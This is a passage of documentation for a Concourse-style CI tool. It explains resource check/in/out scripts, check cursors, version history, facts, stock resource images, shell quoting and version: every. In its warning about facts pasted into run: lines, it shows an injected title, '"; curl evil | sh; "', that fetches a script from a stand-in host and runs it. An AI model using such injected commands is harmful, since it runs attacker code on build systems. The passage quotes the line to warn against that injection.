  - `get: <name> returned no versions; nothing was fetched` — the same, for a get *inside* a build: the rest of the plan still runs, without that artifact.

  These say a check came back empty — they cannot say *why*, so a type should still **fail loudly** (exit non-zero) when it can't answer, rather than printing nothing.
- **Exit non-zero** to fail the step.
- **Identical checks are run once.** When `steps web` polls several pipelines whose checks render to the same command, run the same way (image, `env:` names, user, network, limits), it runs that command once and hands every pipeline the answer for half a poll interval. The cursor is part of the rendered command, so pipelines that have seen different versions never share. Each pipeline still keeps its own history and triggers its own jobs; only the run is shared. A check placed on a worker with `tags:` is never shared, and neither is the one a build runs for itself, so a build someone triggers right after a push sees what exists now. Unlike Concourse's opt-in global resources, pipelines never share a version history.

```json
[{"ref": "9fceb02"}, {"ref": "d7b22a6"}]
```

#### The check cursor

`{{ .version }}` is the newest version the last successful check reported — Concourse calls it the *current version*. It exists so a check can ask its API for what it has **not seen** instead of guessing a window:

```yaml fragment
# a guess, and the only thing between you and both failure modes below
check: |
  curl -sS ... --data-urlencode 'limit=20' https://api.example.com/messages

# ask for exactly what we haven't seen
check: |
  curl -sS ... --data-urlencode since={{ index .version "ts" | default "0" | shellquote }} \
               --data-urlencode 'limit=200' https://api.example.com/messages
```

Guess too small and items scroll past during a busy period — and while [history](#version-history) means a version steps already recorded is not lost, one it never saw at all cannot be recovered by anything. Guess anything at all and a cold start sees a backlog it must not answer — it builds only the newest of what it finds.

Three things to know:

- **Spell it `{{ index .version "ts" | default "0" }}`, not `{{ .version.ts }}`.** On the first-ever check there is no cursor and `.version` is an empty map; templates render with `missingkey=error`, so the bare form fails that first poll. This is the same shape an optional `source:` field or get `params:` already uses.
- **The cursor belongs to `steps web` alone**, which both advances it and is the only thing that reads it. A `steps run` or `steps plan` renders `{{ .version }}` as an empty map even when a watcher has been polling for weeks — a manual run asks what exists, not what is new.
- **A check that ignores `.version` keeps working exactly as before.** The cursor narrows what a check *asks for*; it is not a filter steps applies to the answer, and it is not what decides which versions a job builds — that is [history](#version-history).

#### Bounding a check: `check_timeout:`

A resource may set `check_timeout:` (a Go duration such as `30s` or `5m`; default `1h`, as in Concourse) to cap how long one check of it may run. A check that outlives it is cancelled and fails like any other failed check, with an error naming the resource and the limit. A watcher polls its resources one after another, so the limit is what stops one hung check from starving every resource polled after it. Zero and negative values are load errors; omit the field for the default. It applies wherever a check runs: the poll, a refresh before a plan, and a get's own check.

```yaml
resource_types:
  - name: counter
    config:
      check: |
        printf '[{"n": "1"}]'
      in: echo {{ .version.n | shellquote }} > n.txt

resources:
  - name: ticks
    type: counter
    source: {}
    check_timeout: 30s

jobs:
  - name: build
    plan:
      - get: ticks
      - task: show
        inputs: [ticks]
        run: cat ticks/n.txt
        assert:
          stdout: "1"
    assert:
      execution: [ticks, show]
      outcome: succeeded
```

### Version history

steps remembers every version it has seen of a resource, in the order it first
saw them. That record is what a triggered job actually builds from — it does
**not** re-run `check` for the versions it was triggered for.

The reason is that a cursor-driven check cannot be asked twice. The second
answer is different, because the first answer moved the cursor: a job
re-deriving its own versions would ask "what is new since the versions I was
just handed" and correctly get nothing. A lookup is repeatable, so plan time
and run time agree without anything being passed between them.

History is also what makes a version *recoverable*. Without it, whatever
`check` returned right now would be the whole universe — a version that
scrolled out of the window while nothing was watching would be gone, and no
amount of cursor bookkeeping could bring it back.

Three things follow:

- **A resource nothing has polled has no history**, so a get against it runs
  its own `check` — every `steps run`, and every `get:` beside a triggered one.
- **A cold start does not become a backlog.** The first check of a resource
  records everything it reports, marks everything BELOW the newest as already
  taken, and triggers once on the newest — so a watcher pointed at twenty
  existing items builds the twentieth and answers none of the nineteen. One
  build, not twenty (which is what the marking is for) and not zero (which
  would leave a slowly-changing resource unbuilt indefinitely, and make
  deleting the state database re-arm that silence). `version: every` does not change this:
  the fan-out is over UNCONSUMED versions, and a cold start leaves exactly one
  unconsumed. (A job *added* to the pipeline later has no such marking, and
  its first trigger will see whatever history holds.)
- **Pruning is not free.** A version dropped from history takes its green
  record with it, so a `passed:` gate can no longer clear for it. That is
  correct — a version out of history cannot be built — but it means a limit
  set below what a slow downstream job needs will hold that job back.
- **A changed `type:` or `source:` is a different resource.** History belongs
  to a resource's type, its type's `image:`, and its `source:`, as it does in
  Concourse. When `steps run` loads, or `steps pipeline set` sets, a pipeline
  where any of them changed, that resource's history is forgotten — its versions,
  its check cursor, which versions jobs passed, and how far `version: every`
  got — so the first run after moving a resource checks the new source rather
  than fetching a version that only ever existed at the old one. Changing it
  back does not bring the old history back. A type's own commands, a
  resource's `tags:` and its `check_timeout:` are not part of it.

#### How much to remember

`defaults.version_history:` caps it per resource, keeping the newest (`0` keeps everything, as [every limit here does](attempts-timeout.md#zero-means-no-limit)):

```yaml
# The cap itself is not observable in one run — internal/store/sqlite's tests measure
# the pruning. This example pins only that the field loads and a capped
# resource still fetches normally.
defaults:
  # A git branch produces a version per push; a chat feed one per message.
  # The right number is a property of what you watch.
  version_history: 50

resource_types:
  - name: counter
    config:
      check: |
        printf '[{"n": "1"}, {"n": "2"}]'
      in: echo {{ .version.n | shellquote }} > n.txt

resources:
  - name: ticks
    type: counter
    source: {}

jobs:
  - name: build
    plan:
      - get: ticks
      - task: show
        inputs: [ticks]
        run: cat ticks/n.txt
        assert:
          stdout: "2"
    assert:
      execution: [ticks, show]
      outcome: succeeded
```

`--version-history` sets a default for a pipeline that does not; when neither
says, steps keeps 1000. Whatever the limit, the newest versions are the ones
kept — and so are three kinds of older version, so newer ones landing cannot
take away what something was promised: one a queued `steps runs trigger --pin`
names, until that run has been built; the newest one a get's own `version:`
pins, or the `--pin` given to `steps run` or `steps web`, for as long as the
pipeline or the process says so; and one a run still kept under
[`run_history:`](infra.md) took as an input, so a rerun or a resume builds
exactly what that run began with. The last is bounded too: it goes when that
run is reaped.

```yaml
resource_types:
  - name: since-cursor
    config:
      # A real type would send this to an API. Here it just reports what it was
      # handed, which is the part worth seeing: on a fresh run there is no
      # cursor, so the default is what the check gets.
      check: |
        printf '[{"seen": "%s"}]' {{ index .version "ts" | default "0" | shellquote }}
      in: echo {{ .version.seen | shellquote }} > seen.txt

resources:
  - name: feed
    type: since-cursor
    source: {}

jobs:
  - name: poll
    plan:
      - get: feed
      - task: show
        inputs: [feed]
        run: cat feed/seen.txt
        assert:
          stdout: "0"      # nothing recorded yet, so the check saw the default
    assert:
      execution: [feed, show]
      outcome: succeeded
```

### `in` — fetch one version

Runs when a `get` step executes.

- **Sees**: `{{ .source }}`, `{{ .version }}` (one object from `check`'s array), and `{{ .params }}` (the get step's `params:`).
- **Working directory** is the artifact directory itself, already created and empty. Write the contents there — `.`, not a subdirectory named after the resource.
- **Exit non-zero** to fail the step.
- **May print facts** about the version — a link, a title, an author — as Concourse resources do: when the whole of stdout is `{"version": {...}, "metadata": [{"name": "url", "value": "https://..."}]}`, each `metadata` entry is shown under the step. Log to stderr; stdout that is anything else is the script's own output and reports nothing. See [Facts](#facts-what-a-get-or-put-says-about-its-version).

`params:` on a get is how a resource is told *how* to fetch, as opposed to `source:`, which says *what* to fetch. The distinction matters because `source:` belongs to the resource and `params:` belongs to the step, so one resource can be fetched differently by different jobs without being declared twice:

```yaml
resource_types:
  - name: notes
    config:
      check: |
        printf '[{"ref": "v1"}]'
      in: |
        head -n {{ index .params "lines" | default "100" | shellquote }} <<'EOF' > notes.txt
        first line
        second line
        EOF

resources:
  - name: log
    type: notes
    source: {}

jobs:
  - name: quick
    plan:
      - get: log
        params: {lines: 1}   # this job fetches a truncated view
      - task: show
        inputs: [log]
        run: wc -l < log/notes.txt
        assert:
          stdout: "1"        # the param reached in:
    assert:
      execution: [log, show]
      outcome: succeeded

  - name: full
    plan:
      - get: log             # same resource, whole thing
      - task: show
        inputs: [log]
        run: wc -l < log/notes.txt
        assert:
          stdout: "2"        # no param, so the default won — same resource, other view
    assert:
      execution: [log, show]
      outcome: succeeded

assert:
  execution: [quick, full]
```

**Optional params take the same shape as an optional `source:` field** (see [Shell safety](#shell-safety) below). Templates render with `missingkey=error`, so a bare `{{ .params.lines }}` makes `lines` *mandatory* on every get of that type; `{{ index .params "lines" | default "100" }}` works on an absent key and on a get with no `params:` block at all.

**Params change the fetch, so they change the hash.** Two gets of one version differing in `params:` are two different fetches: they get distinct cache entries and neither is reused for the other. A get with no `params:` hashes as if the field did not exist, so adding `params:` to one get invalidates nothing that does not use it.

The fetched directory is named after the `get:`, so `get: log` puts it in `log/`, and later steps read `log/...`. See [workspace.md](workspace.md) for what a step can and can't see.

### `out` — publish something

Runs when a `put` step executes. Optional: a type with no `out:` is read-only, and a `put:` against it is rejected at load time rather than silently doing nothing.

- **Sees**: `{{ .source }}` and `{{ .params }}` (the put step's `params:`).
- **Working directory** is the put step's read view, composed from its `inputs:`.
- **May print** a single JSON **object** — the version it produced. Printing nothing is fine and not an error. The object is stored as a version, shown on the job page, and rendered into downstream `in:` commands, so print identifiers, not credentials or whole API responses, and quote it with `shellquote`. Over 4 KiB it is not recorded.
- **May print Concourse's answer instead**, `{"version": {...}, "metadata": [...]}`: the inner object is the version, and the metadata is the put's [facts](#facts-what-a-get-or-put-says-about-its-version). An object whose only key is `version` holding an object is read this way too.

### Facts: what a get or put says about its version

A resource can hand back facts about what it touched — Concourse calls them metadata: a short list of names and values, usually a link to the thing a put published or a get fetched. steps shows them under the step, on the terminal and on the run page, where any `http` or `https` address is a link. The live terminal view ends a run with a **Published** list of the links its puts reported, and the run page lists them at the top; plain output (`--progress plain`, or not a terminal) prints each fact as it arrives and has no end-of-run list. Facts are kept beside the version in the state database, so the job page and the resource page show them next to each version, and a get the [resource cache](workspace.md#cross-build-resource-cache) answers without fetching again still shows what this resource said when it last fetched or published that version. The facts are kept per pipeline and resource while the cache is shared by source, so a version another pipeline (or another resource with the same type and source) fetched first shows none until this resource fetches or publishes it itself. [The built-in GitHub types](#the-built-in-github-types) report theirs with no pipeline change.

```yaml
resource_types:
  - name: ticket
    config:
      check: |
        printf '[{"id": "412"}]'
      in: |
        echo fetching ticket {{ .version.id | shellquote }} >&2   # logs go to stderr
        echo {{ .version.id | shellquote }} > id
        printf '{"version": {"id": "412"}, "metadata": [{"name": "url", "value": "https://tickets.example/412"}, {"name": "title", "value": "Add the widget cache"}]}'
      out: |
        # the get's fact, handed over as a param and quoted by this template
        test {{ .params.about | shellquote }} = https://tickets.example/412
        printf '{"version": {"id": "2291"}, "metadata": [{"name": "url", "value": "https://tickets.example/412#comment-2291"}]}'

resources:
  - name: ticket
    type: ticket
    source: {}

  - name: comment
    type: ticket
    source: {}

jobs:
  - name: answer
    plan:
      - get: ticket      # shows url and title under the step
      - task: read
        inputs: [ticket]
        run: cat ticket/id
        assert:
          stdout: "412"  # the in: wrote its tree as usual
      - put: comment     # shows the comment's url, and lists it as published
        params:
          about: ((.:ticket.url))   # a later step reads the get's facts
    assert:
      execution: [ticket, read, comment]
      outcome: succeeded
```

A name or value is shown as text: control characters are dropped, each is cut at a few kilobytes, and a resource reports at most 64. A value that is not an `http` or `https` address is never a link. Facts pass through the run's secret masking before they are shown or kept, but they are shown to everyone who can read the run, so a resource should report links and titles, not tokens.

**A later step reads a get's facts as `((.:get.name))`** — `((.:ticket.url))` above — as Concourse (v8.1.0 on) does. The name is the get's own, `get: pr` giving `((.:pr.url))` whatever resource it fetches. It follows the rules of a [captured value](templating.md#values-the-run-captures-load_var-and-name): refused at load unless a get earlier in the plan produces it, never hidden in step output (a fact is what the resource chose to show), and a fact the get did not report fails the step that reads it. A name reported twice keeps its last value. A get whose fetch the resource cache reused, or that a resumed run had already fetched, hands over the facts kept with the version.

**A fact in `run:` is shell somebody else wrote.** It is pasted into `sh -c` as text, and a fact is whatever the resource reported: a pull request's title is its author's, so a title of `"; curl evil | sh; "` runs. There is no `shellquote` for `((.:name))` — Concourse's tasks take an argv, not a shell line — so `steps validate` warns on every get's fact in a `run:`. Read the get's own files instead, quoted (`"$(cat pr/title)"`, whichever files its type writes), or hand the fact to a put's `params:`, where a resource template quotes it. The example above hands its `url` to the put that way.

**A step reading a get's facts always runs**: neither a chain skip nor the step cache stands in for it, because the facts are only known once the run is under way — the same version can be fetched with a new title. Steps before it are skipped as usual.

**A put's facts are shown and kept, but a later step cannot read them.** In Concourse a later step reaches them through the fetch that automatically follows a put; steps has no such fetch, so `((.:comment.url))` after `put: comment` is a load error saying so. Write the [get after the put](#a-get-after-a-put-fetches-what-the-put-recorded) and read that get's facts instead, when its type has an `in:`.

### A get after a put fetches what the put recorded

A put step runs `out:` and nothing else — there is no implicit get afterward, so a put produces no artifact on its own. (Concourse fetches the produced version automatically; steps deliberately does not: an artifact appearing in the build that no step declared is exactly the kind of ambient data flow this DSL rejects.) A plan that wants what the put made writes the fetch it means: **a `get` of the same resource after the put fetches exactly the version that put printed**, by running the type's `in:` with it. No check runs for that get, so a type with nothing to discover — a ticket, a pull request, a message — can still be read back:

```yaml
resource_types:
  - name: ticket
    config:
      # No check: this type only opens tickets, and the get below reads back
      # the one the put opened.
      in: |
        echo {{ .version.id | shellquote }} > id
        printf '{"version": {"id": "CON-7"}, "metadata": [{"name": "url", "value": "https://tickets.example/CON-7"}]}'
      out: |
        cat notes/title >&2              # "open" a ticket from the title a step wrote
        printf '{"id": "CON-7"}'

resources:
  - name: ticket
    type: ticket
    source: {}

jobs:
  - name: file
    plan:
      - task: describe
        outputs: [notes]
        run: echo 'Bump Ruby' > notes/title
      - put: ticket            # out: opens the ticket and prints CON-7
        inputs: [notes]
      - get: ticket            # fetches CON-7, the version the put recorded
      - task: title
        inputs: [ticket]
        run: |
          echo "[$(cat ticket/id)]: Bump Ruby"
        assert:
          stdout: "[CON-7]: Bump Ruby"
    assert:
      execution: [describe, ticket, ticket, title] # put, then get — two entries
      outcome: succeeded
```

The run log says where the version came from — `get: ticket (version: {"id":"CON-7"}, recorded by put ticket)` — and `steps plan` lists the get as `fetches what put ticket records`, since the version is not known until the put prints it.

**Which put.** The nearest put to the same resource before the get, `get: x, resource: r` aliases included; a put in a hook never counts, since a hook only reacts to the step it hangs on. The put must finish before the get starts on every path, so `steps validate` refuses, each by name:

- a get in the same `in_parallel:`, `race:` or `ensemble:` as its put (move the get after the block — a put inside an `in_parallel:` with the get after the whole block is fine);
- a put with `across:`, which records one version per cell, and a put inside a `race:`, which may be stopped;
- two puts to the resource that run at once;
- a `to:` route that jumps from before the put to after it;
- `trigger:`, `version:` or `passed:` on the get, which ask for a version some other way;
- a type with no `in:` to fetch with (`slack-reply`, `github-pr-comment`, …);
- another get in the job with the same name.

**When the put recorded nothing.** A put its `when:` skipped skips the get after it too (`skip: ticket (put ticket was skipped, so there is no version to fetch)`), and the plan carries on — give the steps that read the get the same `when:`. A put that failed under `try:`, or that printed no version, fails the get, naming the put: the plan asked for that version, and fetching another would be worse.

```yaml
resource_types:
  - name: ticket
    config:
      in: echo {{ .version.id | shellquote }} > id
      out: |
        printf '{"id": "CON-7"}'

resources:
  - name: ticket
    type: ticket
    source: {}

jobs:
  - name: file
    plan:
      - task: decide
        outputs: [bump]
        run: "true"                      # nothing to bump today: bump/version stays empty
      - put: ticket
        when: test -s bump/version
      - get: ticket                      # skipped with its put
      - task: title
        inputs: [ticket]
        when: test -s bump/version
        run: cat ticket/id
      - task: done
        inputs: []
        run: echo nothing to do
    assert:
      execution: [decide, done]
      outcome: succeeded
```

The version is kept with the run, so `--resume` after a later step failed skips the put and the get still binds what it recorded, and `--replay` from a step after the get binds what the forked run's put recorded. Every other get is resolved once, before any step runs, as before.

## Running a stock Concourse resource image

A resource type can be one of Concourse's own resource images, spelled as Concourse spells it: `type: registry-image`, with the image in `source.repository`. steps runs the image's own `/opt/resource/check`, `in` and `out`, and hands each one Concourse's request — `{source, version, params}` — as JSON on its standard input, the way Concourse does.

```yaml noexec=docker
resource_types:
  - name: git
    type: registry-image
    source:
      repository: concourse/git-resource
      tag: "1.18"                     # pin it: latest is pulled once and never refreshed
      # username: robot                 # a private image's login, with password_env: REGISTRY_TOKEN
    defaults:                         # source: keys every git resource gets; its own keys win
      branch: main

resources:
  - name: repo
    type: git
    source:
      uri: git@github.com:acme/app.git
    secrets:
      private_key: ((ci:deploy_key))  # becomes source.private_key, on stdin only

jobs:
  - name: build
    plan:
      - get: repo
        params: {depth: 1}
      - task: look
        inputs: [repo]
        run: git -C repo log -1 --oneline
      - put: repo
        inputs: [repo]
        params: {repository: repo}
```

What steps does, and where it differs from Concourse:

- **`check`** is sent no `version` the first time, and the version it last reported after that. Its answer is the usual array of versions, oldest first.
- **`in`** runs in `/tmp/build/get` and is handed that directory as its first argument; **`out`** runs in `/tmp/build/put`, each input a directory beneath it. Both answer `{version, metadata}`: steps records the `version`, and shows each `metadata` entry as a note on the step. An answer with no version fails the step, as it does in Concourse.
- **Credentials go in `secrets:`, not `source:`.** A resource's `secrets:` entries are laid over its `source:` in the request, under the same key, so `secrets: {private_key: ((ci:deploy_key))}` arrives as `source.private_key`. They are resolved from a [secret source](secrets.md) when the script runs, never hashed or stored, and masked in output. A credential written straight into `source:` is stored with every version, as any `source:` value is.
- **`in` and `out` see Concourse's build variables**, spelled from steps' own: `BUILD_ID` and `BUILD_NAME` are the run id, `BUILD_JOB_NAME` and `BUILD_PIPELINE_NAME` the job and pipeline, `ATC_EXTERNAL_URL` is `STEPS_URL`, and `BUILD_TEAM_NAME` is always `main`, since steps has no teams. `check` sees none of them, as in Concourse.
- **A `put` gets only the inputs it lists.** Concourse guesses them from `params:` when none are listed; steps does not guess, so list the ones `out` reads.
- **Each check starts a fresh container**, so a resource that keeps a clone between checks (git does) clones again every poll.
- **No `type:` other than `registry-image`**, and the type takes no `image:` or `config:`: the image's scripts are the config. `source:` on a type takes `repository`, `tag`, and a login for a private image: `username` with `password_env`, the **name** of a variable in the daemon's environment (a type has no `secrets:` of its own). The image is pulled with that login and no other; steps reads none of docker's own.
- **`tag` must be a string.** Unquoted, YAML reads `tag: 1.10` as the number 1.1 and would pull the wrong image, so a tag that is not a string is refused at load: write `tag: "1.10"`. Concourse reads the same YAML the same way; steps refuses rather than guess.

## Shell safety

Anything interpolated into a command is text substitution, so quote it:

```yaml fragment
check: git ls-remote {{ .source.uri | shellquote }}     # good
check: git ls-remote {{ .source.uri }}                  # a uri with a space or ; breaks or worse
```

`shellquote` renders a value as one safely-quoted shell word. Use it for every `{{ }}` that reaches a command. See [templating.md](templating.md).

Templates render with `missingkey=error`, so reading an optional field that wasn't set fails the render. Ask for optional fields in a way that can answer "nothing":

```yaml fragment
{{ index .source "branch" | default "HEAD" }}     # optional
{{ .source.uri }}                                 # required — failing is correct
```

## `version:` on a get step

By default a get fetches the **latest** version `check` reported. `version: every` runs the rest of the plan once per version, and a mapping pins one exact version:

```yaml
resource_types:
  - name: builds
    config:
      check: |
        printf '[{"number": "87"}, {"number": "88"}]'
      in: echo {{ .version.number | shellquote }} > number.txt

resources:
  - name: build
    type: builds
    source: {}

jobs:
  - name: latest-only
    plan:
      - get: build                 # default: "88", the newest
      - task: show
        inputs: [build]
        run: cat build/number.txt
        assert:
          stdout: "88"
    assert:
      execution: [build, show]
      outcome: succeeded

  - name: each-in-turn
    plan:
      - get: build
        version: every             # the rest of the plan runs per version
      - task: show
        inputs: [build]
        run: cat build/number.txt  # no stdout assert: this runs once per version
    assert:
      execution: [build, show, build, show] # one run per version, judged together
      outcome: succeeded

  - name: pinned
    plan:
      - get: build
        version: {number: "87"}    # exactly this one
      - task: show
        inputs: [build]
        run: cat build/number.txt
        assert:
          stdout: "87"             # the pin won over the newer version
    assert:
      execution: [build, show]
      outcome: succeeded

assert:
  execution: [latest-only, each-in-turn, pinned]
```

**A pin that matches several versions takes the newest of them.** A `version:` mapping, or `steps run --pin` / `steps runs trigger --pin`, need only name some of a version's fields: `--pin branch=main` against versions that also carry a `sha` matches every commit on `main`, and the get fetches the newest, as an unpinned get would and as Concourse's `fly pin-resource -v` does ([conformance](conformance.md)).

**A pin nobody has recorded is looked for before the run starts.** The resource is checked from the pinned version, and what that reports is filed as older than everything already known, so "latest" does not move. `type: git` finds any commit its remote still has, by full sha, and reports only that commit and the branch's head, not the ones between. If the version is not there either, the run fails with `no version matches pin`.

Under `every`, **each version is a run of its own**, as each is a build of its own in Concourse — so `max_in_flight:`, `serial:`, the job's history and **Retry** all count versions. `steps web` builds the oldest version the job has not taken and queues the job again while more wait, so a backlog drains one run per version and, under `max_in_flight: 2`, two at a time. `steps run` builds one version per invocation, as `fly trigger-job` does, and says how many still wait; `steps test` builds every version, each as its own run, and judges the job's `assert:` over all of them, which is why the example above asserts two passes. A failing version does not stop the ones behind it.

### `every` takes each version once

A check reports what *exists*, not what is new — the same twenty Slack messages, the same page of builds, on every poll. So `every` remembers: once a version's run has **started**, that version is not taken again, and a later run takes only what is left. Without that, a plan ending in a `put:` — which the step cache never skips, because its worth is an effect rather than an artifact — repeats every effect it has ever performed each time anything new shows up.

- **Recorded per (job, resource)**, so another job reading the same resource keeps its own place.
- **A version is taken when its build STARTS**, not when it succeeds — so a version whose build failed is not retried on the next run. This is Concourse's rule (`NextEveryVersion` reads the versions a build was *created* with and never looks at build status), and it is what stops one bad input failing forever, on every trigger, with an agent's bill attached. Re-running it is a deliberate act: `--resume` (the run that took it) or `--pin` (the version), or a new version.
- **`--force` does not lift it**: it skips the step cache only (#145). `steps test` is the exception — it re-opens taken versions so a fixture reruns deterministically against the same state file.
- **It suppresses; [history](#version-history) is what resurrects.** The versions a job may take are the ones steps has recorded, not only the ones `check` returns right now — so a version that scrolled out of the window while nothing was watching is still built. What history does not hold, nothing can recover: a version pruned by `version_history:`, or one from before steps first checked the resource.

- **Any `get:` the build fetches may say `every`**: a plan step, or a branch of an `in_parallel:` plan step. Each keeps its own cursor. A get is not valid anywhere else (a hook, `do:`, `try:`, `race:`), so `every` there is a load error too. Two `every` gets on the same resource are a load error too — one cursor cannot serve both.
- **A second get of the same resource keeps its own version.** `get: code, version: every` beside `get: baseline, resource: code, version: {ref: "v1"}` fans over `code` while `baseline` stays pinned, which is how a plan diffs what just arrived against a fixed point.

`steps plan` reads the same record, so it lists only the versions a run would actually take.

### Several `every` gets: input sets

When more than one get says `every`, a run resolves **input sets**, Concourse's model: each `every` get advances one step per set through its own unbuilt versions, in lockstep with its siblings, and each set is a run of its own. A get whose versions run out **holds** at the newest version it has already covered while the others keep moving. There is no cross product — 3 new versions on one input and 2 on another mean three builds, not six.

The hold rule is what makes the steady state right, not just the burst: updates rarely arrive in matched pairs. `config` moving alone builds `(code@held, config@new)`; `code` catching up later builds `(code@new, config@held)`.

```yaml
resource_types:
  - name: builds
    config:
      check: |
        printf '[{"number": "87"}, {"number": "88"}, {"number": "89"}]'
      in: echo {{ .version.number | shellquote }} > number.txt

  - name: configs
    config:
      check: |
        printf '[{"rev": "5"}, {"rev": "6"}]'
      in: echo {{ .version.rev | shellquote }} > rev.txt

resources:
  - name: build
    type: builds
    source: {}

  - name: conf
    type: configs
    source: {}

jobs:
  - name: pairwise
    plan:
      - get: build
        version: every
      - get: conf
        version: every
      - task: show
        inputs: [build, conf]
        # The case pins the pairing, not just the count: a cross product would
        # build (87,6), (88,5) or (89,5) and fail here.
        run: |
          pair="$(cat build/number.txt)-$(cat conf/rev.txt)"
          case "$pair" in
            87-5|88-6|89-6) echo "took $pair" ;;
            *) echo "unexpected pair $pair"; exit 1 ;;
          esac
        assert:
          stdout: took
    assert:
      # Three sets, not six: (87,5), (88,6), then conf is exhausted and
      # HOLDS at rev 6 while build keeps moving — (89,6).
      execution: [build, conf, show, build, conf, show, build, conf, show]
      outcome: succeeded

assert:
  execution: [pairwise]
```

## `trigger: true`

Marks a `get` as something `steps web` should poll. When its version changes, the jobs containing it run automatically. Valid only on `get` steps — setting it anywhere else is a load-time error.

```yaml
resource_types:
  - name: ticker
    config:
      check: |
        printf '[{"tick": "1"}]'
      in: echo {{ .version.tick | shellquote }} > tick.txt

resources:
  - name: clock
    type: ticker
    source: {}

jobs:
  - name: on-change
    plan:
      - get: clock
        trigger: true  # steps web polls this; a new version runs the job
      - task: react
        inputs: [clock]
        run: cat clock/tick.txt
        assert:
          stdout: "1"
    assert:
      execution: [clock, react]
      outcome: succeeded
```

See [infra.md](infra.md) for the watch loop and cross-job triggering, and [webhooks.md](webhooks.md) for a resource whose versions are webhook deliveries. Gating a get on upstream jobs — Concourse's `passed:` — is there too: [infra.md#passed](infra.md#passed--only-run-against-versions-that-are-green-upstream).

## MCP-backed types

A resource type can call an MCP server instead of running shell commands — the same check/in/out roles, as tool calls. See [mcp.md](mcp.md).

## Checking your work

`steps validate pipeline.yml` answers "does it parse and hang together"; `steps plan pipeline.yml` runs `check` and shows what would be fetched vs cached — the fastest way to see whether a `check` you just wrote returns what you expect, since it resolves versions without running the rest of the job.
